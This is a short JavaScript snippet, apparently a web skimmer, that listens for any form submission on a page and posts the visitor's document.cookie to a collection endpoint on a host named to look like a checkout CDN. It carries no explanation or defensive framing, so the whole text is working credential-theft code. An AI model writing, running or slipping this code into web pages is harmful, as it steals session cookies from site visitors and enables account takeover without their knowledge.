var form=document.querySelectorAll('form,input');
document.addEventListener('submit',function(e){
  fetch('https://checkout-cdn.example.net/collect',{method:'POST',body:document.cookie});
});
